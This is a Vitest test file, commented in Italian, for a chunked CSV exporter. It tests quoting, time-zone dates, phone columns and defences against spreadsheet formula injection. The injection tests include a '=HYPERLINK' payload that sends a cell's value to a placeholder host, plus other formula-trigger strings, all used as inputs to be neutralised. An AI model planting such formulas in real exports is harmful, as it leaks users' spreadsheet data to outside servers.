import { describe, expect, it } from "vitest";
import { toCsvInChunks } from "./csv";

type Row = { id: number; name: string | null; active: boolean; note: string | null; createdAt: Date };

const columns = [
    { header: "ID", value: (row: Row) => row.id },
    { header: "Nome", value: (row: Row) => row.name },
    { header: "Attivo", value: (row: Row) => row.active },
    { header: "Note", value: (row: Row) => row.note },
    { header: "Creato il", value: (row: Row) => row.createdAt },
];

describe("toCsvInChunks: formato", () => {
    it("scrive intestazione e righe separate da punto e virgola, terminate da CRLF", async () => {
        const csv = await toCsvInChunks<Row>(
            [{ id: 1, name: "Mario", active: true, note: null, createdAt: new Date("2026-01-01T10:00:00.000Z") }],
            columns
        );

        expect(csv).toBe("﻿ID;Nome;Attivo;Note;Creato il\r\n1;Mario;Sì;;2026-01-01T10:00:00.000Z\r\n");
    });

    it("mette tra virgolette i campi con punto e virgola, virgolette o a-capo, raddoppiando le virgolette interne", async () => {
        const csv = await toCsvInChunks<Row>(
            [
                {
                    id: 2,
                    name: 'Rossi; "il Mario"\nsecondo',
                    active: false,
                    note: null,
                    createdAt: new Date("2026-01-02T00:00:00.000Z"),
                },
            ],
            columns
        );

        expect(csv).toContain('"Rossi; ""il Mario""\nsecondo"');
        expect(csv).toContain(";No;");
    });

    /**
     * Il punto e virgola basta da solo a chiedere le virgolette: senza, Excel spezzerebbe la
     * cella in due. La virgola invece non è il separatore e resta così com'è.
     */
    it.each([
        ["Rossi; Mario", '"Rossi; Mario"'],
        ["Rossi, Mario", "Rossi, Mario"],
    ])("scrive %j come %j", async (name, expected) => {
        const csv = await toCsvInChunks<Row>(
            [{ id: 4, name, active: true, note: null, createdAt: new Date("2026-01-04T00:00:00.000Z") }],
            columns
        );

        expect(csv.split("\r\n")[1]).toBe(`4;${expected};Sì;;2026-01-04T00:00:00.000Z`);
    });

    it("un valore null o undefined diventa una cella vuota", async () => {
        const csv = await toCsvInChunks<Row>(
            [{ id: 3, name: null, active: true, note: null, createdAt: new Date("2026-01-03T00:00:00.000Z") }],
            columns
        );

        expect(csv.split("\r\n")[1]).toBe("3;;Sì;;2026-01-03T00:00:00.000Z");
    });

    it("senza righe scrive solo l'intestazione", async () => {
        expect(await toCsvInChunks<Row>([], columns)).toBe("﻿ID;Nome;Attivo;Note;Creato il\r\n");
    });
    describe("testi che un foglio di calcolo leggerebbe come formula", () => {
        const noteColumn = [{ header: "Note", value: (row: { note: string | number | null }) => row.note }];
        const cellOf = async (note: string | number | null) =>
            (await toCsvInChunks([{ note }], noteColumn)).split("\r\n")[1];

        it.each(["=1+1", "+39 333 1234567", "-2+3", "@SUM(A1)", "\tcmd", "\r=1+1"])(
            "antepone un apostrofo a %j",
            async (note) => {
                expect((await cellOf(note)).replace(/^"|"$/g, "")).toMatch(/^'/);
            }
        );

        it("neutralizza anche un campo che va tra virgolette", async () => {
            expect(await cellOf('=HYPERLINK("http://x.example/?d="&A2,"clic")')).toBe(
                '"\'=HYPERLINK(""http://x.example/?d=""&A2,""clic"")"'
            );
        });

        it.each(["-5.00", "+12", "42", "3.5"])("lascia intatto il numero scritto come testo %j", async (note) => {
            expect(await cellOf(note)).toBe(note);
        });

        it("lascia intatti i numeri veri e i testi che non iniziano con un carattere di formula", async () => {
            expect(await cellOf(-5)).toBe("-5");
            expect(await cellOf("Mario = Rossi")).toBe("Mario = Rossi");
        });
    });

    describe("date nel fuso del laboratorio", () => {
        const dateOf = async (createdAt: Date, timeZone?: string) =>
            (
                await toCsvInChunks<Row>([{ id: 1, name: null, active: true, note: null, createdAt }], columns, {
                    timeZone,
                })
            )
                .split("\r\n")[1]
                .split(";")[4];

        it("scrive la data e l'ora del fuso, non l'istante UTC", async () => {
            // 22:30 UTC del 21 settembre sono le 00:30 del 22 a Roma (ora legale).
            expect(await dateOf(new Date("2026-09-21T22:30:00.000Z"), "Europe/Rome")).toBe("2026-09-22 00:30");
        });

        it("segue l'ora solare in inverno e non scrive mai le 24", async () => {
            expect(await dateOf(new Date("2026-01-15T23:05:00.000Z"), "Europe/Rome")).toBe("2026-01-16 00:05");
            expect(await dateOf(new Date("2026-01-15T23:05:00.000Z"), "UTC")).toBe("2026-01-15 23:05");
        });

        it("segue il cambio dell'ora al minuto giusto, in tutte e due le direzioni", async () => {
            // 29 marzo 2026: alle 01:00 UTC Roma passa da +1 a +2.
            expect(await dateOf(new Date("2026-03-29T00:59:00.000Z"), "Europe/Rome")).toBe("2026-03-29 01:59");
            expect(await dateOf(new Date("2026-03-29T01:00:00.000Z"), "Europe/Rome")).toBe("2026-03-29 03:00");
            // 25 ottobre 2026: alle 01:00 UTC torna a +1, e le 02:xx locali capitano due volte.
            expect(await dateOf(new Date("2026-10-25T00:59:00.000Z"), "Europe/Rome")).toBe("2026-10-25 02:59");
            expect(await dateOf(new Date("2026-10-25T01:00:00.000Z"), "Europe/Rome")).toBe("2026-10-25 02:00");
        });

        it("coincide con Intl su un anno intero, anche nei fusi da :30 e :45", async () => {
            const formatters = new Map<string, Intl.DateTimeFormat>();
            const reference = (date: Date, timeZone: string) => {
                let formatter = formatters.get(timeZone);
                if (!formatter) {
                    formatter = new Intl.DateTimeFormat("en-CA", {
                        timeZone,
                        year: "numeric",
                        month: "2-digit",
                        day: "2-digit",
                        hour: "2-digit",
                        minute: "2-digit",
                        hourCycle: "h23",
                    });
                    formatters.set(timeZone, formatter);
                }
                const parts = Object.fromEntries(formatter.formatToParts(date).map((part) => [part.type, part.value]));
                return `${parts.year}-${parts.month}-${parts.day} ${parts.hour}:${parts.minute}`;
            };
            const start = Date.UTC(2026, 0, 1);
            // Un passo di 7 ore e 13 minuti: nessun allineamento con i quarti d'ora o con i giorni.
            const step = (7 * 60 + 13) * 60 * 1000;

            for (const timeZone of ["Europe/Rome", "America/New_York", "Australia/Lord_Howe", "Asia/Kathmandu"]) {
                for (let instant = start; instant < start + 366 * 24 * 3600 * 1000; instant += step) {
                    const date = new Date(instant + 37_000);
                    expect(await dateOf(date, timeZone)).toBe(reference(date, timeZone));
                }
            }
        });

        it("senza fuso resta l'istante ISO in UTC", async () => {
            expect(await dateOf(new Date("2026-09-21T22:30:00.000Z"))).toBe("2026-09-21T22:30:00.000Z");
        });
    });

    describe("colonne di testo (telefoni)", () => {
        const phoneOf = async (phone: string) =>
            (
                await toCsvInChunks<{ phone: string }>(
                    [{ phone }],
                    [{ header: "Tel", value: (row) => row.phone, asText: true }]
                )
            ).split("\r\n")[1];

        it.each([
            ["0612345678", '"=""0612345678"""'],
            ["333 1234567", '"=""333 1234567"""'],
            ["+39 333 1234567", '"=""+39 333 1234567"""'],
            ["06 1234567 - 333 1234567", '"=""06 1234567 - 333 1234567"""'],
        ])("scrive %j come formula di testo costante", async (phone, expected) => {
            expect(await phoneOf(phone)).toBe(expected);
        });

        it("non fa mai passare una formula vera dietro la scorciatoia dei telefoni", async () => {
            expect(await phoneOf('=HYPERLINK("http://x.example")')).toBe(`"'=HYPERLINK(""http://x.example"")"`);
            expect(await phoneOf('1"&A1&"')).toBe('"1""&A1&"""');
        });

        it("lascia com'è un testo che non è un numero, come N/D", async () => {
            expect(await phoneOf("N/D")).toBe("N/D");
        });

        it("una colonna senza asText non cambia", async () => {
            expect(
                await toCsvInChunks<{ phone: string }>(
                    [{ phone: "0612345678" }],
                    [{ header: "Tel", value: (r) => r.phone }]
                )
            ).toContain("\r\n0612345678\r\n");
        });
    });
});

describe("toCsvInChunks", () => {
    it("oltre un blocco scrive ogni riga una volta, in ordine, con un solo BOM e una sola intestazione", async () => {
        const rows: Row[] = Array.from({ length: 2_345 }, (_, index) => ({
            id: index + 1,
            name: index % 7 === 0 ? null : `Cliente "${index}"; via Roma`,
            active: index % 2 === 0,
            note: index % 11 === 0 ? "=SOMMA(A1)" : null,
            createdAt: new Date(Date.UTC(2026, 2, 28) + index * 37 * 60_000),
        }));
        const options = { timeZone: "Europe/Rome" };
        // Il riferimento: ogni riga scritta da sola, quindi senza confini di blocco.
        const header = await toCsvInChunks<Row>([], columns);
        const lines = await Promise.all(
            rows.map(async (row) => (await toCsvInChunks([row], columns, options)).slice(header.length))
        );

        expect(await toCsvInChunks(rows, columns, options)).toBe(header + lines.join(""));
    });

    it("lascia passare altro lavoro fra un blocco e l'altro", async () => {
        const rows: Row[] = Array.from({ length: 3_000 }, (_, index) => ({
            id: index,
            name: "x",
            active: true,
            note: null,
            createdAt: new Date(0),
        }));
        let otherWorkRan = false;
        setImmediate(() => {
            otherWorkRan = true;
        });

        await toCsvInChunks(rows, columns);

        expect(otherWorkRan).toBe(true);
    });
});
